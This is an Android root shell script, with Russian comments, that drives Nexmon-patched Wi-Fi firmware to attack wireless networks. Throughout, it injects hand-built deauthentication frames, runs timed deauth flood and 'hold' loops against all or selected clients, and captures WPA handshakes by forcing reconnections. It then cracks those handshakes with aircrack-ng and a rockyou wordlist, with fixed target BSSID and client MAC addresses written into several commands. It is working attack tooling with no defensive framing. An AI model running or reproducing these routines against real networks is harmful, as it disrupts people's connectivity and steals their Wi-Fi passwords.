#!/system/bin/sh
# s10ctl — действия для кнопочного пульта (запускать от root)
BIN=/data/local/tmp/wlcmon2
W=/data/local/tmp
hs_verdict() {
  F="$1"
  E=$($BIN eapol "$F" 2>/dev/null | sed -n 's/.*eapol=\([0-9]*\).*/\1/p')
  [ -z "$E" ] && E=0
  echo "EAPOL=$E"
  if [ "$E" -ge 2 ]; then
    echo "РУКОПОЖАТИЕ ЕСТЬ — можно подбирать (кнопка 4)"
  else
    echo "РУКОПОЖАТИЯ НЕТ — нужен клиент, который переподключится в момент захвата"
  fi
}
fw_nexmon() {
  CUR=$(cat /sys/module/dhd/parameters/firmware_path 2>/dev/null)
  [ "$CUR" = "bcmdhd_sta.bin" ] && { /system/bin/ip link set wlan0 up >/dev/null 2>&1; return 0; }
  chmod 666 /sys/module/dhd/parameters/firmware_path 2>/dev/null
  echo -n bcmdhd_sta.bin > /sys/module/dhd/parameters/firmware_path
  /system/bin/cmd wifi set-wifi-enabled disabled >/dev/null 2>&1
  sleep 2
  /system/bin/cmd wifi set-wifi-enabled enabled >/dev/null 2>&1
  sleep 8
  /system/bin/ip link set wlan0 up >/dev/null 2>&1
}
fw_monitor() {
  CUR=$(cat /sys/module/dhd/parameters/firmware_path 2>/dev/null)
  [ "$CUR" = "bcmdhd_mon.bin" ] && return 0
  echo -n bcmdhd_mon.bin > /sys/module/dhd/parameters/firmware_path
  /system/bin/cmd wifi set-wifi-enabled disabled >/dev/null 2>&1
  sleep 2
  /system/bin/cmd wifi set-wifi-enabled enabled >/dev/null 2>&1
  sleep 6
}
SEQ=0
deauth_send() {
  B=$(echo "$1" | tr -d ':')
  DA=$(echo "$2" | tr -d ':')
  i=0
  while [ "$i" -lt "$3" ]; do
    $BIN setch 11 >/dev/null 2>&1
    SEQ=$(( (SEQ + 1) % 4096 ))
    SL=$(printf "%02x" $(( (SEQ << 4) & 0xff )))
    SH=$(printf "%02x" $(( (SEQ >> 4) & 0xff )))
    HX="c0000000${DA}${B}${B}${SL}${SH}0700"
    $BIN inject "$HX" >/dev/null 2>&1
    i=$((i+1)); sleep 0.05
  done
}
case "$1" in
  scan)
    /system/bin/cmd wifi set-wifi-enabled disabled >/dev/null 2>&1
    sleep 3
    /system/bin/ip link set wlan0 up >/dev/null 2>&1
    $BIN scanall
    /system/bin/cmd wifi set-wifi-enabled enabled >/dev/null 2>&1
    ;;
  capturekick2)
    BSSID="$2"; CH="$3"; SECS="${4:-40}"; OUT="${5:-$W/capauto.pcap}"; LIST="$6"
    /system/bin/cmd wifi set-wifi-enabled disabled >/dev/null 2>&1
    sleep 3
    /system/bin/ip link set wlan0 up >/dev/null 2>&1
    $BIN monup 0x100B 2>&1 | tail -2
    $BIN sdump "$SECS" "$OUT" "$CH" "$LIST" 3 "$BSSID" 2>&1 | tail -2
    /system/bin/cmd wifi set-wifi-enabled enabled >/dev/null 2>&1
    hs_verdict "$OUT"
    ;;
  capturekick)
    BSSID="$2"; CH="$3"; SECS="${4:-40}"; OUT="${5:-$W/capauto.pcap}"; TRIES="${6:-2}"
    A=0; E=0
    while [ "$A" -lt "$TRIES" ]; do
      A=$((A+1))
      echo "--- попытка $A/$TRIES ---"
      echo "ищу клиентов..."
      /system/bin/cmd wifi set-wifi-enabled disabled >/dev/null 2>&1
      sleep 3
      /system/bin/ip link set wlan0 up >/dev/null 2>&1
      CL=$($BIN clients "$BSSID" "$CH" 12 2>/dev/null | grep -E '^[0-9a-fA-F:]{17}$' | tr '\n' ',' | sed 's/,$//')
      /system/bin/cmd wifi set-wifi-enabled enabled >/dev/null 2>&1
      echo "клиенты: ${CL:-не найдены}"
      fw_nexmon
      if [ -n "$CL" ]; then
        OLDIFS=$IFS; IFS=','
        for M in $CL; do [ -n "$M" ] && deauth_send "$BSSID" "$M" 6; done
        IFS=$OLDIFS
      fi
      deauth_send "$BSSID" ff:ff:ff:ff:ff:ff 4
      echo "переключаюсь в монитор и ловлю..."
      fw_monitor
      /system/bin/cmd wifi set-wifi-enabled disabled >/dev/null 2>&1
      sleep 3
      /system/bin/ip link set wlan0 up >/dev/null 2>&1
      $BIN sdump "$SECS" "$OUT" 2>&1 | tail -2
      /system/bin/cmd wifi set-wifi-enabled enabled >/dev/null 2>&1
      E=$($BIN eapol "$OUT" 2>/dev/null | sed -n 's/.*eapol=\([0-9]*\).*/\1/p')
      [ -z "$E" ] && E=0
      echo "попытка $A: EAPOL=$E"
      if [ "$E" -ge 2 ]; then break; fi
    done
    hs_verdict "$OUT"
    ;;
  capturehs)
    BSSID="$2"; CH="$3"; SECS="${4:-60}"; OUT="${5:-$W/capauto.pcap}"; TRIES="${6:-1}"
    A=0; E=0
    while [ "$A" -lt "$TRIES" ]; do
      A=$((A+1))
      echo "--- попытка $A из $TRIES ---"
      /system/bin/cmd wifi set-wifi-enabled disabled >/dev/null 2>&1
      sleep 3
      /system/bin/ip link set wlan0 up >/dev/null 2>&1
      $BIN sdump "$SECS" "$OUT" 2>&1 | tail -2
      /system/bin/cmd wifi set-wifi-enabled enabled >/dev/null 2>&1
      E=$($BIN eapol "$OUT" 2>/dev/null | sed -n 's/.*eapol=\([0-9]*\).*/\1/p')
      [ -z "$E" ] && E=0
      echo "попытка $A: EAPOL=$E"
      if [ "$E" -ge 2 ]; then break; fi
    done
    hs_verdict "$OUT"
    ;;
  checkhs|verdict)
    F="${2:-$W/capauto.pcap}"
    hs_verdict "$F"
    ;;
  capture)
    BSSID="$2"; CH="$3"; SECS="${4:-60}"; OUT="${5:-$W/cap.pcap}"
    /system/bin/cmd wifi set-wifi-enabled disabled >/dev/null 2>&1
    sleep 3
    /system/bin/ip link set wlan0 up >/dev/null 2>&1
    $BIN sdump "$SECS" "$OUT" "$CH" 2>&1 | tail -2
    /system/bin/cmd wifi set-wifi-enabled enabled >/dev/null 2>&1
    ls -la "$OUT"
    ;;
  deauth)
    BSSID="$2"; A3="$3"; N=20; CLIENT=""
    case "$A3" in
      [0-9]*) N="$A3" ;;
      ??:*) CLIENT="$A3" ;;
    esac
    [ -n "$4" ] && N="$4"
    B=$(echo "$BSSID" | tr -d ':')
    if [ -n "$CLIENT" ]; then DA=$(echo "$CLIENT" | tr -d ':'); else DA=ffffffffffff; fi
    HX="c0000000${DA}${B}${B}00000700"
    echo "deauth: bssid=$B ssid_hex=$HX n=$N"
    chmod 666 /sys/module/dhd/parameters/firmware_path 2>/dev/null
    echo -n bcmdhd_sta.bin > /sys/module/dhd/parameters/firmware_path
    /system/bin/cmd wifi set-wifi-enabled disabled >/dev/null 2>&1
    sleep 2
    /system/bin/cmd wifi set-wifi-enabled enabled >/dev/null 2>&1
    sleep 8
    /system/bin/ip link set wlan0 up >/dev/null 2>&1
    FW=$(cat /sys/module/dhd/parameters/info_string 2>/dev/null | grep -o '18\.[0-9.]*' | head -1)
    echo "fw=$FW"
    i=0
    while [ "$i" -lt "$N" ]; do $BIN inject "$HX" >/dev/null 2>&1; i=$((i+1)); sleep 0.1; done
    echo "sent $N"
    echo -n bcmdhd_mon.bin > /sys/module/dhd/parameters/firmware_path
    /system/bin/cmd wifi set-wifi-enabled disabled >/dev/null 2>&1
    sleep 2
    /system/bin/cmd wifi set-wifi-enabled enabled >/dev/null 2>&1
    sleep 6
    echo "restored $(cat /sys/module/dhd/parameters/info_string | grep -o '18\.[0-9.]*' | head -1)"
    ;;
  crack)
    CAP="$2"; BSSID="$3"
    /system/bin/aircrack-ng -w "$W/rockyou.txt" -b "$BSSID" "$CAP" 2>&1 | tr '\r' '\n' | tr -d '\033' | sed 's/\[[0-9;]*[A-Za-z]//g' | grep -aE "KEY FOUND|Passphrase not in|No valid|handshake" | uniq | tail -4
    ;;
  bootcheck2)
    dd if=/dev/block/by-name/boot bs=1 count=8 2>/dev/null | od -An -c
    dd if=/dev/block/by-name/boot bs=1 skip=4096 count=16 2>/dev/null | od -An -tx1
    ;;
  bootcheck)
    dd if=/dev/block/by-name/boot bs=1 skip=12139792 count=4 2>/dev/null | od -An -tx1
    ;;
  dbg)
    dmesg 2>/dev/null | grep -iE 'monitor|802.11|trap' | tail -6
    ;;
  monoff)
    /system/bin/cmd wifi set-wifi-enabled disabled 2>&1 | head -2
    sleep 3
    /system/bin/ip link set wlan0 up 2>&1 | head -2
    $BIN sdump 6 /data/local/tmp/m1.pcap 11
    ls -la /data/local/tmp/m1.pcap
    ;;
  helpwifi)
    /system/bin/cmd wifi help 2>&1 | head -40
    ;;
  sys)
    id; cat /proc/self/status 2>/dev/null | grep -E 'CapEff|CapBnd'; cat /proc/self/attr/current
    ;;
  auto)
    BSSID="$2"; CH="$3"; SECS="${4:-60}"; OUT="${5:-$W/capauto.pcap}"
    /system/bin/cmd wifi set-wifi-enabled disabled >/dev/null 2>&1
    sleep 3
    /system/bin/ip link set wlan0 up >/dev/null 2>&1
    $BIN sdump "$SECS" "$OUT" 2>&1 | tail -2
    /system/bin/cmd wifi set-wifi-enabled enabled >/dev/null 2>&1
    ls -la "$OUT"
    echo "--- crack ---"
    timeout 900 /system/bin/aircrack-ng -w "$W/rockyou.txt" -b "$BSSID" "$OUT" 2>&1 | tr '\r' '\n' | tr -d '\033' | sed 's/\[[0-9;]*[A-Za-z]//g' | grep -aE "KEY FOUND|Passphrase not in|No valid|handshake" | uniq | tail -4
    ;;
  clients)
    BSSID="$2"; CH="$3"; SECS="${4:-20}"
    /system/bin/cmd wifi set-wifi-enabled disabled >/dev/null 2>&1
    sleep 3
    /system/bin/ip link set wlan0 up >/dev/null 2>&1
    $BIN clients "$BSSID" "$CH" "$SECS" 2>&1
    /system/bin/cmd wifi set-wifi-enabled enabled >/dev/null 2>&1
    ;;
  flood)
    MODE="$2"; BSSID="$3"; LIST="$4"; DUR="${5:-600}"
    APPD=/data/media/0/Android/data/org.roofvsfox.s10ctl/files
    echo "flood mode=$MODE bssid=$BSSID dur=$DUR list=$LIST"
    rm -f "$APPD/stop" 2>/dev/null
    fw_nexmon
    T0=$(date +%s)
    CY=0
    while :; do
      NOW=$(date +%s)
      if [ $((NOW - T0)) -ge "$DUR" ]; then echo "time is up"; break; fi
      if [ -f "$APPD/stop" ]; then rm -f "$APPD/stop"; echo "stopped by app"; break; fi
      deauth_send "$BSSID" ff:ff:ff:ff:ff:ff 2
      if [ "$MODE" = "all" ]; then
        OLDIFS=$IFS; IFS=','
        for M in $LIST; do [ -n "$M" ] && deauth_send "$BSSID" "$M" 1; done
        IFS=$OLDIFS
      elif [ "$MODE" = "one" ]; then
        deauth_send "$BSSID" "$LIST" 2
      elif [ "$MODE" = "list" ]; then
        OLDIFS=$IFS; IFS=','
        for M in $LIST; do [ -n "$M" ] && deauth_send "$BSSID" "$M" 1; done
        IFS=$OLDIFS
      fi
      CY=$((CY+1))
      sleep 0.2
    done
    echo "cycles=$CY"
    fw_monitor
    echo "done"
    ;;
  kickall)
    BSSID="$2"; LIST="$3"; N="${4:-10}"
    echo "kickall bssid=$BSSID n=$N list=$LIST"
    fw_nexmon
    deauth_send "$BSSID" ff:ff:ff:ff:ff:ff "$N"
    OLDIFS=$IFS; IFS=','
    for M in $LIST; do
      if [ -n "$M" ]; then echo "deauth $M"; deauth_send "$BSSID" "$M" "$N"; fi
    done
    IFS=$OLDIFS
    fw_monitor
    echo "done"
    ;;
  kickmulti)
    BSSID="$2"; LIST="$3"; N="${4:-10}"
    echo "kickmulti bssid=$BSSID n=$N list=$LIST"
    fw_nexmon
    OLDIFS=$IFS; IFS=','
    for M in $LIST; do [ -n "$M" ] && { echo "kick $M"; deauth_send "$BSSID" "$M" "$N"; }; done
    IFS=$OLDIFS
    fw_monitor
    echo done
    ;;
  kick)
    BSSID="$2"; CLIENT="$3"; N="${4:-10}"
    echo "kick bssid=$BSSID client=$CLIENT n=$N"
    fw_nexmon
    deauth_send "$BSSID" "$CLIENT" "$N"
    fw_monitor
    echo "done"
    ;;
  fwm)
    V="$2"
    echo "arg='$V'"
    chmod 666 /sys/module/dhd/parameters/firmware_path 2>&1
    if [ -n "$V" ]; then echo -n "$V" > /sys/module/dhd/parameters/firmware_path; else echo -n "" > /sys/module/dhd/parameters/firmware_path; fi
    /system/bin/cmd wifi set-wifi-enabled disabled >/dev/null 2>&1
    sleep 2
    /system/bin/cmd wifi set-wifi-enabled enabled >/dev/null 2>&1
    sleep 8
    echo "path=$(cat /sys/module/dhd/parameters/firmware_path)"
    cat /sys/module/dhd/parameters/info_string 2>/dev/null | tail -2
    ;;
  injloop)
    i=0; ok=0
    while [ "$i" -lt 10 ]; do
      OUT=$($BIN inject c00000000025d3d01165889e968ac70e889e968ac70e00000700 2>&1)
      echo "i=$i $OUT"
      i=$((i+1))
    done
    ;;
  hold)
    MODE="$2"; BSSID="$3"; LIST="$4"; DUR="${5:-60}"
    APPD=/data/media/0/Android/data/org.roofvsfox.s10ctl/files
    echo "hold mode=$MODE bssid=$BSSID dur=$DUR"
    rm -f "$APPD/stop" 2>/dev/null
    fw_nexmon
    $BIN mononly 0x100B
    T0=$(date +%s); CY=0
    while :; do
      NOW=$(date +%s); [ $((NOW-T0)) -ge "$DUR" ] && break
      [ -f "$APPD/stop" ] && { rm -f "$APPD/stop"; echo stopped; break; }
      deauth_send "$BSSID" ff:ff:ff:ff:ff:ff 1
      if [ "$MODE" = "all" ]; then
        OLDIFS=$IFS; IFS=','
        for M in $LIST; do [ -n "$M" ] && deauth_send "$BSSID" "$M" 2; done
        IFS=$OLDIFS
      elif [ "$MODE" = "one" ]; then
        deauth_send "$BSSID" "$LIST" 2
      elif [ "$MODE" = "list" ]; then
        OLDIFS=$IFS; IFS=','
        for M in $LIST; do [ -n "$M" ] && deauth_send "$BSSID" "$M" 1; done
        IFS=$OLDIFS
      fi
      CY=$((CY+1)); sleep 1.0
    done
    echo "cycles=$CY"
    fw_monitor
    echo done
    ;;
  inj3)
    $BIN mononly 0x100B
    i=0
    while [ "$i" -lt 3 ]; do
      deauth_send 88:9E:96:8A:C7:0E 00:25:D3:D0:11:65 1
      echo "shot $i"
      sleep 3
      i=$((i+1))
    done
    ;;
  injmon)
    $BIN mononly 0x100B
    R=0
    while [ "$R" -lt 4 ]; do
      deauth_send 88:9E:96:8A:C7:0E 00:25:D3:D0:11:65 5
      echo "round $R"
      sleep 3
      R=$((R+1))
    done
    ;;
  airdeauth)
    $BIN monup 0x100B
    LD_PRELOAD=/system/lib64/libnexmon.so /system/bin/aireplay-ng --ignore-negative-one --deauth 3 -a 88:9E:96:8A:C7:0E wlan0 2>&1 | tr '\r' '\n' | tail -5
    ;;
  injrounds)
    R=0
    while [ "$R" -lt 5 ]; do
      deauth_send 88:9E:96:8A:C7:0E 00:25:D3:D0:11:65 5
      echo "round $R done"
      sleep 3
      R=$((R+1))
    done
    ;;
  injtest)
    $BIN inject c00000000025d3d01165889e968ac70e889e968ac70e00000000
    /system/bin/ip link set wlan0 up 2>&1 | head -2
    ;;
  fw)
    cat /sys/module/dhd/parameters/firmware_path 2>&1; echo; cat /sys/module/dhd/parameters/info_string 2>&1 | tail -2
    ;;
  *)
    echo "usage: s10ctl scan|capture|deauth|crack"
    ;;
esac
